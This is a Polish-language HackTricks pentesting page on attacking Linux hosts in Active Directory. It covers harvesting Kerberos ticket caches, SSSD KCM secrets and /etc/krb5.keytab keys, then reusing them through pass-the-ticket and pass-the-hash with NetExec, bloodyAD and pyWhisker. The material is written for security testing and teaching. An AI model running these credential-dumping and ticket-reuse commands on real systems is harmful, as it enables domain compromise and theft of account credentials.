# <span class="translation-source-anchor" id="linux-active-directory"></span>Aktywny katalog Linux

{{#include ../../banners/hacktricks-training.md}}

Maszyna z systemem Linux może również znajdować się w środowisku Active Directory.

Maszyna z systemem Linux w domenie AD może **przechowywać lokalnie dane Kerberos**: pamięci podręczne użytkowników, keytaby maszyn i usług oraz sekrety zarządzane przez SSSD. Te artefakty można zazwyczaj wykorzystać ponownie tak jak każde inne poświadczenia Kerberos. Aby odczytać większość z nich, musisz być użytkownikiem będącym właścicielem biletu albo mieć uprawnienia **root** na maszynie.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="enumeration"></span>Rozpoznanie

### <span class="translation-source-anchor" id="ad-enumeration-from-linux"></span>Enumeracja AD z systemu Linux

Jeśli masz dostęp do AD z systemu Linux (lub do bash w systemie Windows), możesz spróbować użyć [https://github.com/lefayjey/linWinPwn](https://github.com/lefayjey/linWinPwn), aby przeprowadzić enumerację AD.

Możesz też sprawdzić poniższą stronę, aby poznać **inne sposoby enumeracji AD z systemu Linux**:


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

### FreeIPA

FreeIPA jest otwartoźródłową **alternatywą** dla Microsoft Windows **Active Directory**, głównie dla środowisk **Unix** . Łączy kompletny **katalog LDAP** z centrum dystrybucji kluczy MIT **Kerberos** , zapewniając funkcje zarządzania podobne do Active Directory. Wykorzystując system **certyfikatów** Dogtag do zarządzania certyfikatami CA i RA, obsługuje uwierzytelnianie **wieloskładnikowe** , w tym za pomocą kart inteligentnych. SSSD jest zintegrowane z procesami uwierzytelniania w systemach Unix.<sup>[[14]](#references)[[15]](#references)</sup> Więcej informacji:


{{#ref}}
../software-information/freeipa-pentesting.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-joined-host-artefacts"></span>Artefakty hosta dołączonego do domeny

Zanim zajmiesz się biletami, ustal **w jaki sposób host został dołączony do AD** oraz **gdzie faktycznie przechowywane są dane Kerberos**. We współczesnych hostach z systemem Linux odpowiadają za to zazwyczaj `realmd` + `adcli` + `sssd`, a nie tylko zwykłe pliki w `/tmp`.<sup>[[10]](#references)</sup>

```bash
# Is the host joined to a realm/domain?
realm list 2>/dev/null
adcli testjoin 2>/dev/null

# SSSD / Kerberos configuration
grep -R "ad_domain\|krb5_realm\|cache_credentials\|ldap_id_mapping" /etc/sssd/sssd.conf /etc/sssd/conf.d 2>/dev/null
grep -R "default_ccache_name" /etc/krb5.conf /etc/krb5.conf.d 2>/dev/null

# Machine account and local Kerberos artefacts
klist -k /etc/krb5.keytab 2>/dev/null
find /var/lib/sss -maxdepth 3 \( -name '*.ldb' -o -name '.secrets.mkey' -o -name 'ccache_*' \) -ls 2>/dev/null
find /tmp /run/user -maxdepth 2 -name 'krb5cc*' -ls 2>/dev/null
```

Dzięki temu szybko ustalisz, czy host ufa AD, czy SSSD buforuje tożsamości lub bilety oraz czy dostępne są **keytaby maszyn i usług** albo **sekrety KCM** , które można wykorzystać.<sup>[[4]](#references)[[10]](#references)</sup>

Traktuj `/var/lib/sss/db/cache_*.ldb` oddzielnie od pamięci podręcznych biletów Kerberos oraz pliku `/var/lib/sss/secrets/secrets.ldb`. Pliki `cache_*.ldb` mogą zawierać weryfikatory haseł do pracy offline, jeśli dla domeny ustawiono `cache_credentials = true` **i** użytkownik uwierzytelniał się wcześniej na tym hoście. Zwykle można je odczytać tylko z podwyższonymi uprawnieniami. Sam plik pamięci podręcznej ani włączone ustawienie nie dowodzą, że hasło jest użyteczne i aktualne; przed wyciągnięciem takiego wniosku sprawdź efektywne ustawienie dla domeny oraz faktycznie buforowane tożsamości. Zobacz [dokumentację Red Hat dotyczącą pamięci podręcznej poświadczeń SSSD](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/epub/configuring_authentication_and_authorization_in_rhel/overview-single-sign-on_introduction-to-system-authentication). W przypadku odrębnej granicy tożsamości między systemem Linux a AD [mapowanie nazw Kerberos w środowiskach różnych dostawców](https://www.pentestpartners.com/security-blog/a-broken-marriage-abusing-mixed-vendor-kerberos-stacks/) ma znaczenie tylko wtedy, gdy usługa akceptuje bilet i mapuje jego nazwę główną na odpowiednie konto Unix.

Na hoście z `ksu` prawidłowy podmiot Kerberos może uzyskać dostęp do **lokalnego konta docelowego**, w tym konta root, tylko jeśli to konto upoważnia ten podmiot. [Dokumentacja MIT Kerberos opisuje](https://web.mit.edu/Kerberos/www/krb5-latest/doc/user/user_commands/ksu.html) pliki `.k5login` i `.k5users` w katalogu domowym konta docelowego oraz mechanizm mapowania nazw stosowany, gdy nie ma żadnego z nich. Plik `.k5users` może również ograniczać polecenia wykonywane przez `ksu -e`; sama nazwa pliku nie potwierdza dostępu do powłoki. Sprawdź dokładne konto docelowe, właściciela i uprawnienia plików, dostępne do odczytu wpisy autoryzacyjne, dostępne poświadczenie Kerberos oraz efektywne reguły mapowania. Brak dostępu do katalogu domowego root oznacza, że stan autoryzacji pozostaje nieznany. Pasywna enumeracja powinna wyświetlać te ścieżki i uprawnienia, nie żądając biletów ani nie uruchamiając `ksu`.

Zaplanowana kopia zapasowa może pośrednio utworzyć granicę autoryzacji `.k5login`. Jeśli konto o wyższych uprawnieniach rekurencyjnie kopiuje do własnego katalogu domowego katalog, do którego zapis ma użytkownik o niższych uprawnieniach, sprawdź, czy kopia obejmuje ukryte pliki i czy ścieżka docelowa jest efektywnym katalogiem domowym tego konta, oraz czy właściciel wynikowego pliku jest akceptowany przez usługę logowania Kerberos. Na przykład [dokumentacja rsync informuje](https://download.samba.org/pub/rsync/rsync.1.html), że `-a --no-owner` powoduje, iż nowo utworzone pliki docelowe należą do użytkownika odbierającego. [Dokumentacja MIT Kerberos opisuje](https://web.mit.edu/kerberos/www/krb5-latest/doc/user/user_config/k5login.html), jak podmiot zapisany w pliku `.k5login` tego użytkownika może uzyskać autoryzowany dostęp. Potwierdź tożsamość RunAs zadania zaplanowanego, dostęp do zapisu w źródle, efektywne opcje rsync, logowanie z obsługą GSSAPI oraz ważny bilet dla wymienionego podmiotu; katalog źródłowy z prawem zapisu ani samo zaplanowane polecenie rsync nie dowodzą, że ta ścieżka działa.

Dostępny do odczytu plik keytab wymaga też osobnej weryfikacji konkretnego podmiotu. Keytab zawierający podmiot o nazwie sugerującej uprawnienia administracyjne sam w sobie nie dowodzi posiadania uprawnień administracyjnych: [polityka `kadm5.acl` KDC](https://web.mit.edu/Kerberos/www/krb5-1.22/doc/admin/conf_files/kadm5_acl.html) określa dozwolone operacje dla podmiotów. Przed uznaniem dostępu do keytab za drogę do uzyskania uprawnień root osobno sprawdź podmiot, efektywną listę ACL oraz autoryzację lokalną `ksu` lub logowania. Pasywna analiza może wyświetlić ścieżkę do keytab i jego uprawnienia bez używania zawartych w nim kluczy ani kontaktowania się z KDC.

## <span class="translation-source-anchor" id="playing-with-tickets"></span>Zabawa biletami

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Przekazywanie biletu

Na tej stronie znajdziesz różne miejsca, w których można **znaleźć bilety Kerberos na hoście z systemem Linux**. Na następnej stronie dowiesz się, jak przekształcić te bilety w formacie CCache na format Kirbi (wymagany w systemie Windows), a także jak przeprowadzić atak PTT:


{{#ref}}
../../windows-hardening/active-directory-methodology/pass-the-ticket.md
{{#endref}}

Jeśli interesują Cię **procedury pozyskiwania biletów specyficzne dla systemu Linux** (`FILE`, `DIR`, `KEYRING`, `KCM`, `/proc` itd.), zajrzyj na dedykowaną stronę:

{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/harvesting-tickets-from-linux.md
{{#endref}}

### <span class="translation-source-anchor" id="ccache-ticket-reuse-from-tmp"></span>Ponowne użycie biletów CCACHE z /tmp

Pliki CCACHE to formaty binarne służące do **przechowywania poświadczeń Kerberos**. `FILE:/tmp/krb5cc_%{uid}` jest nadal powszechnie używany, ale we współczesnych wdrożeniach Linuksa stosuje się również `DIR:/run/user/%{uid}/krb5cc*`, `KEYRING:persistent:%{uid}` lub `KCM:%{uid}`. Zanim założysz, że bilety znajdują się w `/tmp`, sprawdź zmienną środowiskową **`KRB5CCNAME`** oraz ustawienie `default_ccache_name`.<sup>[[1]](#references)[[3]](#references)</sup>

```bash
# Where is the current process reading credentials from?
env | grep KRB5CCNAME
grep -R "default_ccache_name" /etc/krb5.conf /etc/krb5.conf.d 2>/dev/null
klist -l 2>/dev/null

# FILE / DIR caches commonly seen on joined Linux hosts
find /tmp /run/user -maxdepth 2 -name 'krb5cc*' -ls 2>/dev/null

# Prepare to reuse a FILE cache
export KRB5CCNAME=/tmp/krb5cc_1000
klist
```

### <span class="translation-source-anchor" id="ccache-ticket-reuse-from-keyring"></span>Ponowne użycie biletów CCACHE z keyring

**Bilety Kerberos przechowywane w pamięci procesu można wyodrębnić**, zwłaszcza gdy ochrona ptrace na maszynie jest wyłączona (`/proc/sys/kernel/yama/ptrace_scope`). Przydatne narzędzie do tego celu można znaleźć pod adresem [https://github.com/TarlogicSecurity/tickey](https://github.com/TarlogicSecurity/tickey); ułatwia ono wyodrębnianie przez wstrzykiwanie kodu do sesji i zrzucanie biletów do `/tmp`.<sup>[[1]](#references)[[16]](#references)</sup>

Aby skonfigurować i używać tego narzędzia, wykonaj poniższe kroki:

```bash
git clone https://github.com/TarlogicSecurity/tickey
cd tickey/tickey
make CONF=Release
/tmp/tickey -i
```

Ta procedura spróbuje wstrzyknąć kod do różnych sesji. Powodzenie sygnalizuje zapisaniem wyodrębnionych biletów w `/tmp`, zgodnie z konwencją nazewnictwa `__krb_UID.ccache`.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ccache-ticket-reuse-from-sssd-kcm"></span>Ponowne użycie biletów CCACHE z SSSD KCM

SSSD przechowuje kopię bazy danych w lokalizacji `/var/lib/sss/secrets/secrets.ldb`. Odpowiadający jej klucz jest zapisany jako ukryty plik w lokalizacji `/var/lib/sss/secrets/.secrets.mkey`. Domyślnie klucz można odczytać tylko z uprawnieniami **root** .<sup>[[4]](#references)</sup>

Uruchomienie **`SSSDKCMExtractor`** z parametrami --database i --key spowoduje przeanalizowanie bazy danych i **odszyfrowanie wpisów tajnych**.<sup>[[4]](#references)</sup>

```bash
git clone https://github.com/fireeye/SSSDKCMExtractor
python3 SSSDKCMExtractor.py --database secrets.ldb --key secrets.mkey
```

Ekstraktor wypisuje surowe ładunki JSON Kerberos; przed operacjami pass-the-cache/pass-the-ticket przekonwertuj je do użytecznej pamięci podręcznej biletów lub innego formatu biletów.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="quick-keytab-triage"></span>Szybka analiza keytabów

```bash
# Inspect available principals and enctypes
klist -k -e /etc/krb5.keytab

# Request a TGT directly from the keytab
kinit -k -t /etc/krb5.keytab 'host/web01.domain.local@DOMAIN.LOCAL'
klist
```

### <span class="translation-source-anchor" id="extract-accounts-from-etckrb5keytab"></span>Wyodrębnianie kont z /etc/krb5.keytab

Klucze kont usług, niezbędne usługom działającym z uprawnieniami roota, są bezpiecznie przechowywane w plikach **`/etc/krb5.keytab`** . Klucze te, pełniące funkcję haseł do usług, wymagają ścisłej poufności.<sup>[[5]](#references)</sup>

Do sprawdzenia zawartości pliku keytab można użyć **`klist`** . W systemie Linux polecenie `klist -k -K -e` wyświetla nazwy główne, numery wersji kluczy, typy szyfrowania oraz surowy materiał kluczowy. Jeśli typ klucza to **23 / RC4-HMAC**, jego wartość jest również **skrótem NT** tego podmiotu.<sup>[[6]](#references)[[17]](#references)</sup>

```bash
klist -k -K -e /etc/krb5.keytab
# RC4-HMAC entries expose reusable NTLM material; AES entries do not
```

Użytkownicy Linuksa mogą skorzystać z **`KeyTabExtract`** , aby wyodrębnić skrót RC4 HMAC, który można wykorzystać do ponownego użycia skrótu NTLM. Pamiętaj, że jest to pomocne tylko wtedy, gdy keytab nadal zawiera materiał **etype 23 / RC4-HMAC** . W środowiskach używających wyłącznie **AES** możesz nie uzyskać skrótu NT nadającego się do ponownego użycia, ale nadal możesz uwierzytelniać się bezpośrednio za pomocą keytabu przez Kerberos.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

```bash
python3 keytabextract.py krb5.keytab
# Expected output varies based on hash availability
```

W systemie macOS narzędzie **`bifrost`** służy do analizy plików keytab.<sup>[[8]](#references)</sup>

```bash
./bifrost -action dump -source keytab -path /path/to/your/file
```

Korzystając z wyodrębnionych informacji o koncie i skrócie, można nawiązywać połączenia z serwerami za pomocą narzędzi takich jak **`NetExec`**.<sup>[[9]](#references)</sup>

```bash
# NTLM/RC4 material recovered from etype 23 entries
nxc smb 10.XXX.XXX.XXX -u 'ServiceAccount$' -H "HashPlaceholder" -d "YourDOMAIN"

# Or reuse a Kerberos cache directly
KRB5CCNAME=owned.ccache nxc smb <DC_FQDN> --use-kcache
```

### <span class="translation-source-anchor" id="reuse-the-machine-account-from-etckrb5keytab"></span>Ponowne użycie konta komputera z `/etc/krb5.keytab`

W systemach przyłączonych do domeny za pomocą `realmd`/`adcli`/`sssd` plik `/etc/krb5.keytab` zwykle zawiera **konto komputera** oraz jeden lub więcej **podmiotów głównych hosta/usługi**. Jeśli masz uprawnienia **root**, nie ograniczaj się do zrzucenia zawartości: użyj jednego z podmiotów głównych wymienionych przez `klist -k`, aby zażądać biletu TGT i działać jako sam host Linux.<sup>[[10]](#references)</sup>

```bash
# Identify usable principals first
klist -k /etc/krb5.keytab

# Then request a TGT with one of the listed principals
kinit -k -t /etc/krb5.keytab 'host/web01.domain.local@DOMAIN.LOCAL'
klist

# Validate LDAP / service access using that machine identity
ldapwhoami -Y GSSAPI -H ldap://dc.domain.local
kvno ldap/dc.domain.local
```

Jest to szczególnie przydatne, gdy **obiekt komputera** ma delegowane uprawnienia w AD albo gdy host może pobierać inne wpisy tajne, takie jak **gMSA**.<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="reuse-stolen-kerberos-material-with-linux-first-ad-tooling"></span>Ponowne użycie skradzionych danych Kerberos za pomocą narzędzi AD stworzonych z myślą o Linuksie

Gdy masz już prawidłowy `ccache` lub użyteczny keytab, możesz działać bezpośrednio na AD **z poziomu Linuksa** , bez wcześniejszego konwertowania wszystkiego do formatów Windows. Wiele nowoczesnych narzędzi natywnie obsługuje uwierzytelnianie `KRB5CCNAME` / Kerberos.<sup>[[9]](#references)[[11]](#references)[[12]](#references)</sup>

```bash
# Reuse a stolen cache with bloodyAD for LDAP-side actions
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local get object 'CN=Domain Admins,CN=Users,DC=corp,DC=local'

# Reuse the same cache with pyWhisker when you already have write access
KRB5CCNAME=owned.ccache python3 pywhisker.py -d corp.local -k --dc-ip dc.corp.local \
  --target 'WEB01$' --action list
```

To dobry pomost między **działaniami po uzyskaniu dostępu w Linuksie** a **nadużywaniem obiektów AD**. Informacje o samych ścieżkach nadużywania obiektów znajdziesz tutaj:

{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

{{#ref}}
../../windows-hardening/active-directory-methodology/acl-persistence-abuse/shadow-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="linux-gmsa--managed-service-account-artefacts"></span>Artefakty gMSA / kont usług zarządzanych w Linuksie

Nowsze wdrożenia Linuksa mogą bezpośrednio korzystać z **kont usług zarządzanych** w AD. W praktyce oznacza to, że po przejęciu serwera z Linuksem możesz znaleźć nie tylko keytab hosta, ale również **keytaby specyficzne dla usług** wygenerowane na podstawie gMSA. Warto sprawdzić między innymi `/etc/gmsad.conf`, pliki konfiguracyjne specyficzne dla wdrożenia oraz dodatkowe pliki `*.keytab` w katalogu `/etc`.<sup>[[2]](#references)[[13]](#references)</sup>

```bash
# Look for gMSA-related configuration and extra keytabs
grep -R "gMSA_\|principal =\|keytab =" /etc/gmsad.conf /etc/gmsad.d 2>/dev/null
find /etc -maxdepth 2 -name '*.keytab' -ls 2>/dev/null

# Inspect the host keytab and any service keytab you find
klist -kt /etc/krb5.keytab
klist -kt /etc/service.keytab

# If a service/gMSA keytab exists, request a TGT with it
kinit -kt /etc/service.keytab 'svc_web$@DOMAIN.LOCAL'
klist
```

Daje to możliwość wielokrotnego użycia tożsamości Kerberos dla SPN-ów przypisanych do tego gMSA **bez dotykania jakiegokolwiek punktu końcowego z systemem Windows**.<sup>[[13]](#references)</sup> Informacje o nadużywaniu gMSA/dMSA po stronie **domeny** , po uzyskaniu wyższych uprawnień w AD, znajdziesz tutaj:

{{#ref}}
../../windows-hardening/active-directory-methodology/golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Kerberos (II): Jak zaatakować Kerberos?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [Dostęp do AD za pomocą zarządzanego konta usługi – bezpośrednia integracja systemów RHEL z Active Directory](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/integrating_rhel_systems_directly_with_windows_active_directory/assembly_accessing-ad-with-a-managed-service-account_integrating-rhel-systems-directly-with-active-directory)
- [3] [Zmienne środowiskowe Kerberos – dokumentacja MIT Kerberos](https://web.mit.edu/Kerberos/krb5-latest/doc/user/user_config/kerberos.html)
- [4] [SSSDKCMExtractor](https://github.com/mandiant/SSSDKCMExtractor)
- [5] [keytab – dokumentacja MIT Kerberos](https://web.mit.edu/kerberos/krb5-latest/doc/basic/keytab_def.html)
- [6] [RFC 4757: Typy szyfrowania Kerberos RC4-HMAC używane przez Microsoft Windows](https://www.rfc-editor.org/rfc/rfc4757)
- [7] [KeyTabExtract](https://github.com/sosdave/KeyTabExtract)
- [8] [bifrost](https://github.com/its-a-feature/bifrost)
- [9] [Korzystanie z Kerberos | NetExec](https://www.netexec.wiki/getting-started/using-kerberos)
- [10] [Wykrywanie domen tożsamości i dołączanie do nich | Red Hat Enterprise Linux](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/windows_integration_guide/realmd-domain)
- [11] [Podręcznik użytkownika bloodyAD](https://github.com/CravateRouge/bloodyAD/wiki/User-Guide)
- [12] [pyWhisker](https://github.com/ShutdownRepo/pywhisker)
- [13] [gmsad](https://github.com/cea-sec/gmsad)
- [14] [Informacje | dokumentacja FreeIPA](https://www.freeipa.org/About.html)
- [15] [Informacje o wydaniu FreeIPA 4.11.0](https://www.freeipa.org/release-notes/4-11-0.html)
- [16] [Yama – dokumentacja jądra Linuksa](https://docs.kernel.org/admin-guide/LSM/Yama.html)
- [17] [klist – dokumentacja MIT Kerberos](https://web.mit.edu/kerberos/krb5-current/doc/user/user_commands/klist.html)

{{#include ../../banners/hacktricks-training.md}}
